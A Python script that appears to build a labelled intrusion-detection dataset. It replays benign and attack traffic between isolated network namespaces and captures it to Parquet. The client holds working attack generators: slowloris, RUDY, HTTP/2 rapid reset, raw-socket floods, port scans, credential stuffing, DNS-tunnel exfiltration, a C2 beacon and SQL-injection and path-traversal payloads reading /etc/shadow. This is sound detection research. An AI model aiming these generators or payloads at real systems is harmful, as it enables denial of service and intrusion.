#!/usr/bin/env python3
"""Real-stack 17-scenario Modern C-I-A wire-capture factory.

Every packet is produced by real kernel TCP/UDP/TLS/HTTP/DNS stacks in an
isolated netns pair, captured off the real veth with tcpdump, and turned
into ABI-locked Parquet rows by og-extract-v2. No synthetic features.

Per scenario TWO seed-disjoint captures are written:
  split_cohort=train_pool   (seeds 101..103)
  split_cohort=heldout_eval (seeds 201..202)
so a model cannot memorize one hardcoded script signature.

Output: <out-dir>/og_modern_cia/*.parquet (dataset_id og_modern_cia),
plus <out-dir>/modern_cia_capture_summary.json.

Usage: python3 scripts/v2_capture_modern_cia.py [--out-dir DIR]
       [--reps-scale 1.0] [--time-scale 0.02] [--keep-pcap]
Requires root (netns) and tcpdump/openssl; h2 is optional (HTTP/2
scenarios fall back to HTTP/1.1-over-TLS and say so).
"""
import argparse
import json
import os
import shutil
import signal
import subprocess
import sys
import tempfile
import time
from pathlib import Path

REPO = Path(__file__).resolve().parents[1]
if str(REPO) not in sys.path:
    sys.path.insert(0, str(REPO))

from control_plane.v2 import parquet_io  # noqa: E402
from control_plane.v2.adapters import common  # noqa: E402

EXTRACTOR = str(REPO / "tools" / "og_extract_v2" / "og-extract-v2")
CNS, SNS = "ogc1c_c", "ogc1c_s"
CIF, SIF = "veth-c", "veth-s"
CIP, SIP = "10.66.0.1", "10.66.0.2"

SERVER_PY = r'''import http.server, socket, socketserver, ssl, sys, threading, time

MODE, PORT = sys.argv[1], int(sys.argv[2])
CERT = sys.argv[3] if len(sys.argv) > 3 else ""


class H(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _send(self, code, body=b""):
        self.send_response(code)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if body:
            try:
                self.wfile.write(body)
            except OSError:
                pass

    def do_GET(self):
        if self.path.startswith("/login"):
            self._send(401)
        elif self.path.startswith("/big"):
            self._send(200, b"B" * 200000)
        else:
            self._send(200, b"ok")

    def do_POST(self):
        total = 0
        if (self.headers.get("Transfer-Encoding") or "").lower() == "chunked":
            while True:
                line = self.rfile.readline().strip()
                try:
                    n = int(line.split(b";")[0], 16)
                except ValueError:
                    break
                if n == 0:
                    self.rfile.readline()
                    break
                total += len(self.rfile.read(n))
                self.rfile.readline()
        else:
            n = int(self.headers.get("Content-Length") or 0)
            if n:
                total = len(self.rfile.read(n))
        if self.path.startswith("/login"):
            self._send(401)
        elif self.path.startswith("/slow"):
            self.send_response(200)
            self.send_header("Content-Length", "50")
            self.end_headers()
            for _ in range(50):
                try:
                    self.wfile.write(b"x")
                    self.wfile.flush()
                except OSError:
                    return
                time.sleep(0.01)
        else:
            self._send(200, b"ack:%d" % total)


class Srv(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True

    def handle_error(self, request, client_address):
        pass  # clients abort connections on purpose


def tls_ctx(alpn):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(CERT)
    ctx.set_alpn_protocols(alpn)
    return ctx


def serve_http(tls):
    srv = Srv(("0.0.0.0", PORT), H)
    if tls:
        srv.socket = tls_ctx(["h2", "http/1.1"]).wrap_socket(
            srv.socket, server_side=True)
    srv.serve_forever()


def serve_h2():
    import h2.config, h2.connection, h2.events
    ctx = tls_ctx(["h2"])
    ls = socket.socket()
    ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    ls.bind(("0.0.0.0", PORT))
    ls.listen(128)

    def handle(raw):
        try:
            s = ctx.wrap_socket(raw, server_side=True)
        except OSError:
            raw.close()
            return
        conn = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=False))
        conn.initiate_connection()
        try:
            s.sendall(conn.data_to_send())
            while True:
                data = s.recv(65535)
                if not data:
                    break
                for ev in conn.receive_data(data):
                    if isinstance(ev, h2.events.RequestReceived):
                        conn.send_headers(ev.stream_id,
                                          [(":status", "200"),
                                           ("content-length", "2")])
                        conn.send_data(ev.stream_id, b"ok", end_stream=True)
                    elif isinstance(ev, h2.events.DataReceived):
                        conn.acknowledge_received_data(
                            ev.flow_controlled_length, ev.stream_id)
                s.sendall(conn.data_to_send())
        except OSError:
            pass
        s.close()

    while True:
        raw, _ = ls.accept()
        threading.Thread(target=handle, args=(raw,), daemon=True).start()


def serve_dns():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("0.0.0.0", PORT))
    while True:
        data, addr = s.recvfrom(4096)
        if len(data) < 12:
            continue
        resp = (data[:2] + b"\x81\x80" + data[4:6] +
                b"\x00\x01\x00\x00\x00\x00" + data[12:] +
                b"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04\x01\x02\x03\x04")
        s.sendto(resp, addr)


def serve_tcp():
    ls = socket.socket()
    ls.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    ls.bind(("0.0.0.0", PORT))
    ls.listen(128)

    def handle(c):
        try:
            while True:
                data = c.recv(65535)
                if not data:
                    break
                if b"BIG" in data:
                    c.sendall(b"D" * 1000000)
                else:
                    c.sendall(b"resp:%d" % len(data))
        except OSError:
            pass
        c.close()

    while True:
        c, _ = ls.accept()
        threading.Thread(target=handle, args=(c,), daemon=True).start()


if MODE == "http":
    serve_http(False)
elif MODE == "tls_http":
    serve_http(True)
elif MODE == "h2":
    serve_h2()
elif MODE == "dns":
    serve_dns()
elif MODE == "tcp":
    serve_tcp()
else:
    sys.exit("unknown server mode: " + MODE)
'''

CLIENT_PY = r'''import random, socket, ssl, struct, sys, time

SC, PORT, CERT, SEED, COHORT, TSCALE = (sys.argv[1], int(sys.argv[2]),
    sys.argv[3], int(sys.argv[4]), sys.argv[5], float(sys.argv[6]))
IP = "10.66.0.2"
r = random.Random(SEED)
try:
    import h2.config, h2.connection, h2.events
    H2 = True
except ImportError:
    H2 = False


def sleep(x):
    time.sleep(max(0.0, x * TSCALE))


def tls(sni="example.test", ciphers=None, alpn=("http/1.1",)):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    if ciphers:
        ctx.set_ciphers(ciphers)
    ctx.set_alpn_protocols(list(alpn))
    s = socket.create_connection((IP, PORT), timeout=10)
    return ctx.wrap_socket(s, server_hostname=sni)


def http(s, method="GET", path="/", body=None, host="example.test"):
    head = "%s %s HTTP/1.1\r\nHost: %s\r\n" % (method, path, host)
    if body is not None:
        head += "Content-Length: %d\r\n" % len(body)
    head += "Connection: keep-alive\r\n\r\n"
    s.sendall(head.encode() + (body or b""))
    try:
        return s.recv(4096)
    except OSError:
        return b""


def tcp():
    return socket.create_connection((IP, PORT), timeout=10)


def h2_conn(s):
    cfg = h2.config.H2Configuration(client_side=True, header_encoding="utf-8")
    c = h2.connection.H2Connection(config=cfg)
    c.initiate_connection()
    s.sendall(c.data_to_send())
    return c


def h2_stream(c, s, sid, path="/", data=None):
    hdrs = [(":method", "GET"), (":path", path), (":scheme", "https"),
            (":authority", "example.test")]
    c.send_headers(sid, hdrs, end_stream=data is None)
    if data is not None:
        c.send_data(sid, data, end_stream=True)
    s.sendall(c.data_to_send())


def h2_drain(c, s, rounds=2):
    s.settimeout(0.05)
    for _ in range(rounds):
        try:
            d = s.recv(65535)
        except OSError:
            return
        if not d:
            return
        for ev in c.receive_data(d):
            if isinstance(ev, h2.events.DataReceived):
                c.acknowledge_received_data(ev.flow_controlled_length,
                                            ev.stream_id)
        try:
            s.sendall(c.data_to_send())
        except OSError:
            return


def b32(n):
    alpha = "abcdefghijklmnopqrstuvwxyz234567"
    return "".join(r.choice(alpha) for _ in range(n))


def dns_query(qname):
    q = b"".join(bytes([len(p)]) + p.encode()
                 for p in qname.split(".")) + b"\x00"
    pkt = (struct.pack("!HHHHHH", r.randrange(65536), 0x0100, 1, 0, 0, 0)
           + q + struct.pack("!HH", 1, 1))
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    s.sendto(pkt, (IP, PORT))
    try:
        s.recvfrom(4096)
    except OSError:
        pass
    s.close()


def random_sni():
    return r.choice(["a.test", "api.example.test", "cdn.example.test",
                     "very-long-subdomain-name.api.example.test",
                     "x1.example.test", "images.static.example.test"])


CIPHER_PROFILES = [
    None,  # library default
    "ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384",
    "ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-AES256-GCM-SHA384:"
    "ECDHE-RSA-CHACHA20-POLY1305:AES128-GCM-SHA256",
    "AES256-GCM-SHA384:AES128-GCM-SHA256",
]


def random_ciphers():
    return r.choice(CIPHER_PROFILES)


# --- Group 1: hard-negative modern benign -------------------------------

def sc_benign_http2_tls():
    for _ in range(30):
        s = tls(sni=random_sni(), ciphers=random_ciphers(),
                alpn=("h2", "http/1.1"))
        if H2 and s.selected_alpn_protocol() == "h2":
            c = h2_conn(s)
            for k in range(r.randint(1, 4)):
                h2_stream(c, s, 2 * k + 1, path="/p%d" % r.randrange(9))
                h2_drain(c, s, 2)
        else:
            http(s)
        s.close()
        sleep(r.uniform(0.002, 0.02))


def sc_benign_keepalive_burst():
    for _ in range(30):
        s = socket.create_connection((IP, PORT), timeout=10)
        for _ in range(r.randint(20, 50)):
            http(s, path="/k%d" % r.randrange(1000))
            sleep(r.uniform(0.05, 0.4) * 0.05)
        s.close()


def sc_benign_chunked_upload():
    for i in range(40):
        s = socket.create_connection((IP, PORT), timeout=10)
        if i % 2 == 0:  # half over TLS with varied ClientHello profiles
            s.close()
            s = tls(sni=random_sni(), ciphers=random_ciphers())
        size = r.randint(10000, 200000)
        chunk = bytes(r.randrange(256) for _ in range(4096))
        s.sendall(b"POST /upload HTTP/1.1\r\nHost: example.test\r\n"
                  b"Transfer-Encoding: chunked\r\n\r\n")
        try:
            for i in range(0, size, 8192):
                part = chunk[:min(8192, size - i)]
                s.sendall(b"%x\r\n" % len(part) + part + b"\r\n")
            s.sendall(b"0\r\n\r\n")
            s.recv(4096)
        except OSError:
            pass
        s.close()
        sleep(r.uniform(0.001, 0.01))


def sc_benign_dns_normal():
    names = ["www.github.com", "cdn.cloudflare.net", "api.stripe.com",
             "mail.google.com", "docs.python.org"]
    for _ in range(800):
        dns_query(r.choice(names))


def sc_benign_dns_cdn_high_entropy():
    """Hard negative: real cloud/CDN names are long AND high entropy."""
    names = ["d3k8f9a2b7c1e4.cloudfront.net", "e29481.dscx.akamaiedge.net",
             "prod-us-east-1-a9f2.s3.amazonaws.com", "a1b2-c3d4.edgekey.net",
             "x7f2k9q1.cdn.cloudflare.net", "shop16.prod.akamai.net"]
    for _ in range(800):
        dns_query(r.choice(names))


def sc_benign_lossy_mobile():
    for _ in range(20):
        try:
            s = tls(sni=random_sni())
            http(s)
            s.close()
        except OSError:
            pass
        sleep(r.uniform(0.002, 0.02))


# --- Group 2: availability attacks --------------------------------------

def sc_atk_slowloris():
    socks = []
    for _ in range(30):
        try:
            s = socket.create_connection((IP, PORT), timeout=10)
            s.sendall(b"GET / HTTP/1.1\r\nHost: example.test\r\n")
            socks.append(s)
        except OSError:
            pass
    for _ in range(8):
        for s in socks:
            try:
                s.sendall(b"X-Pad: %d\r\n" % r.randrange(1000))
            except OSError:
                pass
        sleep(r.uniform(0.3, 1.8))
    for s in socks:
        s.close()


def sc_atk_rudy():
    for _ in range(10):
        try:
            s = socket.create_connection((IP, PORT), timeout=10)
            s.sendall(b"POST /slow HTTP/1.1\r\nHost: example.test\r\n"
                      b"Content-Length: 100000\r\n\r\n")
            for _ in range(r.randint(6, 12)):
                s.sendall(b"z" * r.randint(1, 16))
                sleep(r.uniform(0.2, 1.0))
            s.close()
        except OSError:
            pass


def sc_atk_slowread():
    for _ in range(20):
        try:
            s = socket.create_connection((IP, PORT), timeout=10)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 1024)
            s.sendall(b"GET /big HTTP/1.1\r\nHost: example.test\r\n\r\n")
            for _ in range(5):
                sleep(r.uniform(0.1, 0.5))
                s.recv(64)
            s.close()
        except OSError:
            pass


def sc_atk_http2_rapid_reset():
    for _ in range(10):
        if not H2:
            return
        s = tls(sni=random_sni(), ciphers=random_ciphers(), alpn=("h2",))
        c = h2_conn(s)
        sid = 1
        for _ in range(r.randint(40, 120)):
            h2_stream(c, s, sid, path="/r%d" % sid)
            c.reset_stream(sid)
            s.sendall(c.data_to_send())
            sid += 2
        s.close()


def sc_atk_syn_ack_udp_flood():
    for _ in range(150):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.2)
        try:
            s.connect_ex((IP, r.randrange(1, 65000)))
        finally:
            s.close()
    u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    for _ in range(300):
        u.sendto(bytes(r.randrange(256)
                       for _ in range(r.randint(20, 200))),
                 (IP, r.randrange(1, 65000)))
    u.close()
    raw = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    for _ in range(200):
        tcp = struct.pack("!HHIIBBHHH", r.randrange(1024, 65000), 80,
                          r.randrange(2**32), 0, 5 << 4, 0x10, 8192, 0, 0)
        ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(tcp),
                         r.randrange(65536), 0, 64, 6, 0,
                         socket.inet_aton(IP), socket.inet_aton(IP))
        raw.sendto(ip + tcp, (IP, 0))
    raw.close()
'''

CLIENT_PY += r'''
# --- Group 3: confidentiality / data theft ------------------------------

def sc_atk_bulk_tls_exfil():
    for _ in range(30):
        sni = random_sni() if r.random() < 0.5 else "example.test"
        s = tls(sni=sni, ciphers=random_ciphers())
        size = r.randint(50000, 500000)
        unit = bytes(r.randrange(256) for _ in range(8192))
        body = (unit * (size // 8192 + 1))[:size]
        http(s, method="POST", path="/upload", body=body)
        s.close()
        sleep(r.uniform(0.001, 0.005))


def sc_atk_dns_tunnel_exfil():
    for _ in range(700):
        dns_query("%s.exfil.bad.test" % b32(r.randint(45, 63)))


def sc_atk_https_c2_beacon():
    for _ in range(20):
        s = tls(sni=random_sni(), ciphers=random_ciphers())
        http(s, method="POST", path="/c2",
             body=b"checkin:%d" % r.randrange(10000))
        s.close()
        sleep(r.uniform(0.05, 0.3) * r.uniform(0.8, 1.2))


def sc_atk_reverse_shell_dump():
    for _ in range(20):
        s = tcp()
        s.sendall(b"cmd:whoami\n")
        try:
            s.recv(4096)
        except OSError:
            pass
        for _ in range(r.randint(3, 8)):
            s.sendall(b"DUMP" + bytes(r.randrange(256)
                                      for _ in range(r.randint(4096, 65536))))
            try:
                s.recv(65535)
            except OSError:
                break
        s.close()


# --- Group 4: integrity / scan / abuse ---------------------------------

def sc_atk_fast_portscan():
    for _ in range(1000):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.1)
        try:
            s.connect_ex((IP, r.randrange(1, 65000)))
        finally:
            s.close()


def sc_atk_stealth_portscan():
    """Low-rate scan: ~10-20 distinct ports per second (unscaled pacing)."""
    for _ in range(9):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(0.1)
        try:
            s.connect_ex((IP, r.randrange(1, 65000)))
        finally:
            s.close()
        time.sleep(r.uniform(0.03, 0.05))


def sc_atk_cred_stuffing_api():
    for _ in range(200):
        s = socket.create_connection((IP, PORT), timeout=10)
        body = ("user=u%d&pass=p%d"
                % (r.randrange(1000), r.randrange(100000))).encode()
        http(s, method="POST", path="/login", body=body)
        s.close()


def sc_atk_http_sqli_abuse():
    payloads = ["/search?q=%27%20OR%201%3D1--",
                "/item?id=1%20UNION%20SELECT%20pw",
                "/../../etc/passwd", "/api?cmd=%3Bcat%20/etc/shadow"]
    for _ in range(200):
        s = socket.create_connection((IP, PORT), timeout=10)
        http(s, path=r.choice(payloads))
        s.close()


def sc_atk_keepalive_mimicry():
    for _ in range(20):
        s = socket.create_connection((IP, PORT), timeout=10)
        for _ in range(r.randint(10, 25)):
            http(s)
        for _ in range(r.randint(6, 12)):
            try:
                s.sendall(b"X-Slow: %d\r\n" % r.randrange(1000))
            except OSError:
                break
            sleep(r.uniform(0.2, 1.0))
        s.close()


SCEN = {
    "benign_http2_tls": sc_benign_http2_tls,
    "benign_keepalive_burst": sc_benign_keepalive_burst,
    "benign_chunked_upload": sc_benign_chunked_upload,
    "benign_dns_normal": sc_benign_dns_normal,
    "benign_dns_cdn_high_entropy": sc_benign_dns_cdn_high_entropy,
    "benign_lossy_mobile": sc_benign_lossy_mobile,
    "atk_slowloris": sc_atk_slowloris,
    "atk_rudy": sc_atk_rudy,
    "atk_slowread": sc_atk_slowread,
    "atk_http2_rapid_reset": sc_atk_http2_rapid_reset,
    "atk_syn_ack_udp_flood": sc_atk_syn_ack_udp_flood,
    "atk_bulk_tls_exfil": sc_atk_bulk_tls_exfil,
    "atk_dns_tunnel_exfil": sc_atk_dns_tunnel_exfil,
    "atk_https_c2_beacon": sc_atk_https_c2_beacon,
    "atk_reverse_shell_dump": sc_atk_reverse_shell_dump,
    "atk_fast_portscan": sc_atk_fast_portscan,
    "atk_stealth_portscan": sc_atk_stealth_portscan,
    "atk_cred_stuffing_api": sc_atk_cred_stuffing_api,
    "atk_http_sqli_abuse": sc_atk_http_sqli_abuse,
    "atk_keepalive_mimicry": sc_atk_keepalive_mimicry,
}
SCEN[SC]()
'''

# id, y_bin, y_family, server mode ("h2_or_tls" falls back to tls_http)
SCENARIOS = [
    ("benign_http2_tls", 0, 0, "h2_or_tls", 443),
    ("benign_keepalive_burst", 0, 0, "http", 8080),
    ("benign_chunked_upload", 0, 0, "tls_http", 443),
    ("benign_dns_normal", 0, 0, "dns", 53),
    ("benign_dns_cdn_high_entropy", 0, 0, "dns", 53),
    ("benign_lossy_mobile", 0, 0, "http", 8080),
    ("atk_slowloris", 1, 1, "http", 8080),
    ("atk_rudy", 1, 1, "http", 8080),
    ("atk_slowread", 1, 1, "http", 8080),
    ("atk_http2_rapid_reset", 1, 1, "h2", 8443),
    ("atk_syn_ack_udp_flood", 1, 1, "http", 8080),
    ("atk_bulk_tls_exfil", 1, 2, "tls_http", 443),
    ("atk_dns_tunnel_exfil", 1, 2, "dns", 53),
    ("atk_https_c2_beacon", 1, 2, "tls_http", 443),
    ("atk_reverse_shell_dump", 1, 2, "tcp", 9000),
    ("atk_fast_portscan", 1, 3, "http", 8080),
    ("atk_stealth_portscan", 1, 3, "http", 8080),
    ("atk_cred_stuffing_api", 1, 3, "http", 8080),
    ("atk_http_sqli_abuse", 1, 3, "http", 8080),
    ("atk_keepalive_mimicry", 1, 3, "http", 8080),
]
COHORTS = [("train_pool", [101, 102, 103]), ("heldout_eval", [201, 202])]


def sh(cmd, ns=None, check=True, timeout=60):
    full = (["ip", "netns", "exec", ns] if ns else []) + cmd
    return subprocess.run(full, capture_output=True, text=True,
                          timeout=timeout, check=check)


def cleanup_ns():
    for ns in (CNS, SNS):
        subprocess.run(["ip", "netns", "del", ns], capture_output=True)
    subprocess.run(["ip", "link", "del", CIF], capture_output=True)


def setup_ns():
    cleanup_ns()
    sh(["ip", "netns", "add", CNS])
    sh(["ip", "netns", "add", SNS])
    sh(["ip", "link", "add", CIF, "type", "veth", "peer", "name", SIF])
    sh(["ip", "link", "set", CIF, "netns", CNS])
    sh(["ip", "link", "set", SIF, "netns", SNS])
    for ns, ifc, ip in ((CNS, CIF, CIP + "/24"), (SNS, SIF, SIP + "/24")):
        sh(["ip", "addr", "add", ip, "dev", ifc], ns=ns)
        sh(["ip", "link", "set", ifc, "up"], ns=ns)
        sh(["ip", "link", "set", "lo", "up"], ns=ns)


def verify_clean():
    ns_list = subprocess.run(["ip", "netns", "list"], capture_output=True,
                             text=True).stdout
    leftover_ns = [ln for ln in ns_list.splitlines()
                   if CNS in ln or SNS in ln]
    pgs = subprocess.run(["pgrep", "-af", "ogc1c_|veth-c|conn.log"],
                         capture_output=True, text=True).stdout
    leftover_proc = [ln for ln in pgs.splitlines() if "pgrep" not in ln]
    return {"leftover_namespaces": leftover_ns,
            "leftover_processes": leftover_proc,
            "clean": not leftover_ns and not leftover_proc}


def _server(mode, port, cert, work):
    return subprocess.Popen(
        ["ip", "netns", "exec", SNS, "python3", "-B",
         str(work / "server.py"), mode, str(port), cert],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def _capture(pcap):
    return subprocess.Popen(
        ["ip", "netns", "exec", CNS, "tcpdump", "-i", CIF, "-w", str(pcap),
         "-U", "-q"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def run_capture(sc, cohort, seeds, work, out_dir, time_scale, h2_ok):
    sid = sc[0]
    pcap = work / ("%s__%s.pcap" % (sid, cohort))
    mode, port = sc[3], sc[4]
    if mode == "h2_or_tls":
        mode, port = ("h2", 8443) if h2_ok else ("tls_http", 443)
    srv = _server(mode, port, str(work / "cert.pem"), work)
    time.sleep(0.15)
    cap = _capture(pcap)
    time.sleep(0.15)
    netem = False
    t0 = time.time()
    traffic_s = stop_s = extract_s = 0.0
    try:
        if sid == "benign_lossy_mobile":
            sh(["tc", "qdisc", "add", "dev", CIF, "root", "netem",
                "delay", "10ms", "5ms", "loss", "1%"], ns=CNS)
            netem = True
        for seed in seeds:
            try:
                subprocess.run(
                    ["ip", "netns", "exec", CNS, "python3", "-B",
                     str(work / "client.py"), sid, str(port),
                     str(work / "cert.pem"), str(seed), cohort,
                     str(time_scale)],
                    timeout=60, check=True, capture_output=True)
            except subprocess.CalledProcessError as exc:
                raise RuntimeError(
                    "client %s seed %d failed rc=%d: %s"
                    % (sid, seed, exc.returncode,
                       (exc.stderr or b"").decode("utf-8", "replace")[-900:]))
        traffic_s = round(time.time() - t0, 2)
    finally:
        t_stop = time.time()
        if netem:
            sh(["tc", "qdisc", "del", "dev", CIF, "root"], ns=CNS, check=False)
        time.sleep(0.2)
        cap.send_signal(signal.SIGINT)
        cap.wait(timeout=10)
        srv.terminate()
        srv.wait(timeout=10)
        stop_s = round(time.time() - t_stop, 2)
    t_ext = time.time()
    csv = parquet_io.temp_csv()
    try:
        subprocess.run([EXTRACTOR, "-i", str(pcap), "-o", csv],
                       check=True, capture_output=True, timeout=60)
        label = (sc[1], sc[2], "modern_" + sid)
        st = common.shard_from_csv(csv, "og_modern_cia", pcap.name,
                                   str(out_dir), lambda r: label)
    finally:
        Path(csv).unlink(missing_ok=True)
    rec = {"seeds": list(seeds), "flows": st["flows"],
           "rows": st["rows_written"], "stages": st["stages"],
           "parquet_bytes": st["parquet_bytes"],
           "pcap_bytes": pcap.stat().st_size,
           "traffic_s": traffic_s, "stop_s": stop_s,
           "extract_s": round(time.time() - t_ext, 2),
           "elapsed_s": round(time.time() - t0, 2)}
    return rec, pcap


def main(argv=None):
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--out-dir", default="/tmp/og_v2_phase1c_modern")
    ap.add_argument("--time-scale", type=float, default=0.01,
                    help="scale real-world think times so the run fits")
    ap.add_argument("--max-runtime-s", type=float, default=170.0)
    ap.add_argument("--keep-pcap", action="store_true")
    ap.add_argument("--json-out", default=None)
    a = ap.parse_args(argv)
    if os.geteuid() != 0:
        raise SystemExit("must run as root (netns)")
    if not os.path.isfile(EXTRACTOR):
        raise SystemExit("extractor not built: %s" % EXTRACTOR)
    import importlib.util

    h2_ok = importlib.util.find_spec("h2") is not None
    out = Path(a.out_dir)
    shard_dir = out / "og_modern_cia"
    work = out / "work"
    shutil.rmtree(out, ignore_errors=True)
    shard_dir.mkdir(parents=True)
    work.mkdir(parents=True)
    (work / "server.py").write_text(SERVER_PY, encoding="utf-8")
    (work / "client.py").write_text(CLIENT_PY, encoding="utf-8")
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048",
                    "-nodes", "-keyout", str(work / "key.pem"),
                    "-out", str(work / "cert.pem"), "-days", "1",
                    "-subj", "/CN=example.test"],
                   check=True, capture_output=True)
    # load_cert_chain(certfile) wants cert AND key in one PEM file.
    with open(work / "cert.pem", "ab") as f:
        f.write((work / "key.pem").read_bytes())
    summary = {"h2_available": h2_ok, "time_scale": a.time_scale,
               "scenarios": {}, "stopped": None}
    t0 = time.time()
    setup_ns()
    try:
        for sc in SCENARIOS:
            if time.time() - t0 > a.max_runtime_s:
                summary["stopped"] = "max_runtime_reached"
                break
            if sc[0] == "atk_http2_rapid_reset" and not h2_ok:
                summary["scenarios"][sc[0]] = {"skipped": "h2 not installed"}
                continue
            summary["scenarios"][sc[0]] = {}
            for cohort, seeds in COHORTS:
                rec, pcap = run_capture(sc, cohort, seeds, work, shard_dir,
                                        a.time_scale, h2_ok)
                summary["scenarios"][sc[0]][cohort] = rec
                print("%-28s %-13s flows=%-6d rows=%-6d stages=%s"
                      % (sc[0], cohort, rec["flows"], rec["rows"],
                         rec["stages"]))
                if not a.keep_pcap:
                    pcap.unlink(missing_ok=True)
    finally:
        cleanup_ns()
    summary["teardown"] = verify_clean()
    summary["elapsed_s"] = round(time.time() - t0, 2)
    summary["total_flows"] = sum(
        c.get("flows", 0) for s in summary["scenarios"].values()
        for c in s.values() if isinstance(c, dict))
    parquet_io.write_json(str(out / "modern_cia_capture_summary.json"),
                         summary)
    if a.json_out:
        parquet_io.write_json(a.json_out, summary)
    print(json.dumps({"total_flows": summary["total_flows"],
                      "elapsed_s": summary["elapsed_s"],
                      "teardown": summary["teardown"],
                      "stopped": summary["stopped"]}, indent=2))
    return 0 if summary["teardown"]["clean"] else 1


if __name__ == "__main__":
    sys.exit(main())


